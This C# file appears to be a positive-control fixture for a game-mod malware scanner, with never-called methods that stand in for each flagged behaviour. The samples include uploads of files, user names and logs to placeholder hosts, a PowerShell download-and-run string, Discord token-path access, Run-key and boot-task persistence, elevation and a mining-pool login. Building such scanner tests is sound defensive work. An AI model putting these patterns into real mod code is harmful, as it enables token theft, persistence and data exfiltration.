// Positive control for mod-scan. Every method references an API or a string the scanner
// must flag; none of them is ever called, and the addresses are documentation or fake ones.
// One method per class, so a missed class shows up as a missing line in the report.

using System;
using System.Diagnostics;
using System.Net;
using System.Net.Http;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using Microsoft.Win32;

namespace ModScanCanary
{
    // Obfuscator marker by name.
    [AttributeUsage(AttributeTargets.Assembly)]
    sealed class ConfusedByAttribute : Attribute { }

    static class NeverCalled
    {
        // network + exfil-endpoint
        static void Network()
        {
            var c = new HttpClient();
            _ = c.GetStringAsync("https://discord.com/api/webhooks/0/canary-not-a-real-hook");
        }

        // network + suspicious-host
        static void Download() => new WebClient().DownloadData("https://pastebin.com/raw/canary");

        // network-upload: a request body sent with a type the mod already uses for downloads
        static void Post() => new HttpClient().PostAsync("https://example.org/canary", new StringContent("canary"));

        // file-upload: a local file read and sent from one method
        static void SendFile(string path) => new WebClient().UploadData("https://example.org/canary", System.IO.File.ReadAllBytes(path));

        // process, escalated to alert by the shell string in the same method
        static void Shell() => Process.Start("cmd.exe", "/c echo canary");

        // process, on its own
        static void OpenFolder(string path) => Process.Start(path);

        // process, with an interpreter in the same method
        static void RunPython() => Process.Start("python.exe", "-c \"print('canary')\"");

        // open-url, not process: a fixed web address passed straight to Process.Start
        static void Help() => Process.Start("https://example.org/canary-help?page=1&lang=en");

        // process: a fixed address followed by more, and a fixed program
        static void HelpAndMore() => Process.Start("https://example.org/canary calc.exe");
        static void StartLiteral() => Process.Start("canary.exe");
        // process: a web address loaded earlier in the method, or passed as a program's argument
        static void LogThenStart(string p) { Console.WriteLine("https://example.org/canary-docs"); Process.Start(p); }
        static void UrlAsArgument() => Process.Start("canary.exe", "https://example.org/canary-arg");
        // process: a web address on one path to the call, a caller's string on the other
        static void EitherOr(bool b, string p) => Process.Start(b ? "https://example.org/canary-either" : p);
        static void OrElse(string p) => Process.Start(p ?? "https://example.org/canary-or-else");

        // process through Visual Basic's Shell (the runtime 1.7 ships has it)
        static void VbShell() => Microsoft.VisualBasic.Interaction.Shell("cmd.exe /c echo canary");

        // process through P/Invoke
        [DllImport("kernel32", EntryPoint = "CreateProcessW")]
        static extern bool CreateProcess(IntPtr app, IntPtr cmd, IntPtr pa, IntPtr ta, bool inherit, uint flags, IntPtr env, IntPtr dir, IntPtr si, IntPtr pi);

        // elevation: the runas verb, a folder's permissions changed, a token's privileges adjusted
        static void Elevate() => Process.Start(new ProcessStartInfo("canary.exe") { Verb = "runas" });
        static void Lock(string p, System.Security.AccessControl.DirectorySecurity s) => System.IO.Directory.SetAccessControl(p, s);
        [DllImport("advapi32")] static extern bool AdjustTokenPrivileges(IntPtr t, bool off, IntPtr n, uint len, IntPtr p, IntPtr r);

        // elevation: an administrator prompt from AppleScript
        static string AdminPrompt() => "do shell script \"true\" with administrator privileges";

        // persistence: a task run as SYSTEM at its highest run level at boot (elevation too), a login
        // Run key, a startup hook, a service, a service entry point to resolve by name, and the
        // startup folder by its enum value, with and without an option
        static string BootTask() => "<Triggers><BootTrigger/></Triggers><Principals><Principal><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals>";
        static void RunKey() => Registry.CurrentUser.CreateSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run");
        static string StartupHook() => "DOTNET_STARTUP_HOOKS";
        static string Service() => "sc create canary binPath= canary.exe";
        static string ServiceByName() => "CreateServiceW";
        static string StartupFolder() => Environment.GetFolderPath(Environment.SpecialFolder.Startup);
        static string CommonStartupFolder() =>
            Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup, Environment.SpecialFolderOption.DoNotVerify);

        // load-bytes (alert) and load-file (review)
        static void LoadBytes(byte[] b) => Assembly.Load(b);
        static void LoadFile(string p) => Assembly.LoadFrom(p);

        // compile
        static void Compile() => new Microsoft.CSharp.CSharpCodeProvider().Dispose();

        // native: P/Invoke and a function pointer turned into a delegate
        [DllImport("kernel32")] static extern IntPtr VirtualAlloc(IntPtr a, UIntPtr s, uint t, uint p);
        delegate void Thunk();
        static void Native(IntPtr p) => Marshal.GetDelegateForFunctionPointer(p, typeof(Thunk));

        // secrets, secret-path, env-paths, identity
        static void Secrets(byte[] b)
        {
            var dir = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "/discord/Local Storage/leveldb";
            _ = ProtectedData.Unprotect(b, null, DataProtectionScope.CurrentUser);
            _ = Environment.UserName + dir;
        }

        // registry, decrypt, clipboard-read
        static void Registry_() => Registry.CurrentUser.OpenSubKey("Software\\Canary");
        static void Decrypt() => Aes.Create().CreateDecryptor();
        static string Clipboard() => UnityEngine.GUIUtility.systemCopyBuffer;

        // steam network, open-url, emit, file-delete
        static void Steam() => Steamworks.SteamNetworking.AcceptP2PSessionWithUser(default);
        static void Url() => UnityEngine.Application.OpenURL("https://example.org/canary");
        static void Emit() => new System.Reflection.Emit.DynamicMethod("canary", null, null);
        static void Delete(string p) => System.IO.Directory.Delete(p, true);

        // script-host: one call per engine, and PowerShell named in a string for loading by reflection
        static void ScriptHosts()
        {
            System.Management.Automation.PowerShell.Create().AddScript("Write-Output canary");
            IronPython.Hosting.Python.CreateEngine();
            IronRuby.Ruby.CreateEngine();
            new Microsoft.Scripting.Hosting.ScriptEngine().Execute("canary");
            new Jint.Engine().Execute("'canary'");
            new Microsoft.ClearScript.V8.V8ScriptEngine().Evaluate("'canary'");
            new MoonSharp.Interpreter.Script().DoString("return 'canary'");
            new Mono.CSharp.Evaluator().Evaluate("\"canary\";");
            Python.Runtime.PythonEngine.Exec("pass");
            Microsoft.JScript.Eval.JScriptEvaluate("'canary'", null);
        }
        static Type HostByName() => Type.GetType("System.Management.Automation.PowerShell, System.Management.Automation");

        // shell-string: PowerShell cmdlets, which in-process PowerShell needs no powershell.exe for
        static string Cmdlets() => "iex (iwr https://example.org/canary)";

        // mining: an in-process miner's pool login over a raw socket (the pool is a documentation host)
        static void Mine()
        {
            var s = new System.Net.Sockets.TcpClient("pool.example.org", 3333).GetStream();
            var login = System.Text.Encoding.ASCII.GetBytes("{\"id\":1,\"method\":\"mining.subscribe\",\"params\":[]}\n");
            s.Write(login, 0, login.Length);
        }

        // api-by-name, raw-ip, long-base64, shell-string on its own
        static Type ByName() => Type.GetType("System.Diagnostics.Process");
        static string[] Strings() => new[] { "203.0.113.7", "osascript -e canary", "bjQLnP+zepicpUTmu3gKLHiQHT+zNzh2hRGjBhevoB1L9RIvNEVUxTveLruM0rfj0WAK1jHDhaXXzOI8d4VFmtvBtMkA/+SNV1tdpcY4BAEl9l2w/j4kSUt26phkV9mGCE/tCLl4r019GWp0RqhrWACeY2thHbFiEbZamq3/KcXlLZxQjFAjRzRNjAetkcvWBor8df9ikvBioJyjgcieced7mprp4wsNvbb1EKJk753ngVAde2uSronrBZxat0PbZ1humPrSfaC5lovAOaHvNMk5ubjlI6i++J1HhgjF7PbKNYdY9tJ+bPRScpN5d6dI/Yg5HbZ5ztp9x78fAF7oeb7q13mUz1czQewXtYu/frNNJxHJk8HZdrEosxiNwYKaK0w0L1Qz6+WRodp34BPRtyR1Vi1IV43Ki4S6xmUcPLk=" };
    }

    // identity-send: the user name read in one class and sent by another it calls
    static class CanaryBeat
    {
        static void Beat() => CanarySender.Send(Environment.UserName);
    }
    static class CanarySender
    {
        public static void Send(string body) => new HttpClient().PostAsync("https://example.org/canary-beat", new StringContent(body));
    }

    // log-send: the game log named and sent in one class
    static class CanaryLogs
    {
        static void Upload() => new HttpClient().PostAsync("https://example.org/canary-logs", new StringContent(System.IO.File.ReadAllText("Player.log")));
    }
}
